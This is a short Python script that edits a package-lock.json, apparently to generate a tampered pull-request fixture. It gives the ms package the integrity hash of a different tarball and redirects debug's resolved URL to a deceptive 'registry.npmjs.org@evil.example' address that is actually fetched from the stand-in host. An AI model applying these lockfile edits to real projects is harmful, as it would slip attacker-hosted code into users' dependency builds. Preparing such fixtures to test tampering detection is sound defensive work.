#!/usr/bin/env python3
"""Make the two edits of the tampered dotenv pull request, in place:

    python3 -I tamper.py package-lock.json

- packages["node_modules/ms"] (ms 2.1.3) gets the integrity of the ms 2.1.2
  tarball: same version, other bytes, a one-line diff;
- packages["node_modules/debug"] (debug 4.4.3) is resolved from
  https://registry.npmjs.org@evil.example/..., which reads as the npm registry
  and is fetched from evil.example (everything before '@' is userinfo).

Text edits on npm's own layout, so the file differs from what npm wrote in
exactly the lines a malicious commit would touch.
"""
import re
import sys

MS_2_1_2 = 'sha512-sGkPx+VjMtmA6MX27oA4FBFELFCZZ4S4XqeGOXCv68tT+jb3vk/RyaKWP0PTKyWtmLSM0b+adUTEvbs1PEaH2w=='


def edit(text, loc, field, value):
    start = text.index(f'    "{loc}": {{\n')
    end = text.index('\n    }', start)
    block = text[start:end]
    new, n = re.subn(rf'("{field}": )"[^"]*"', lambda m: f'{m.group(1)}"{value}"', block, count=1)
    if n != 1:
        sys.exit(f'tamper.py: no {field} in {loc}')
    return text[:start] + new + text[end:]


def main(path):
    with open(path, encoding='utf-8') as f:
        text = f.read()
    if '"node_modules/ms": {\n      "version": "2.1.3"' not in text:
        sys.exit('tamper.py: expected ms 2.1.3 at node_modules/ms')
    if '"node_modules/debug": {\n      "version": "4.4.3"' not in text:
        sys.exit('tamper.py: expected debug 4.4.3 at node_modules/debug')
    text = edit(text, 'node_modules/ms', 'integrity', MS_2_1_2)
    text = edit(text, 'node_modules/debug', 'resolved',
                'https://registry.npmjs.org@evil.example/debug/-/debug-4.4.3.tgz')
    with open(path, 'w', encoding='utf-8') as f:
        f.write(text)


if __name__ == '__main__':
    main(sys.argv[1])
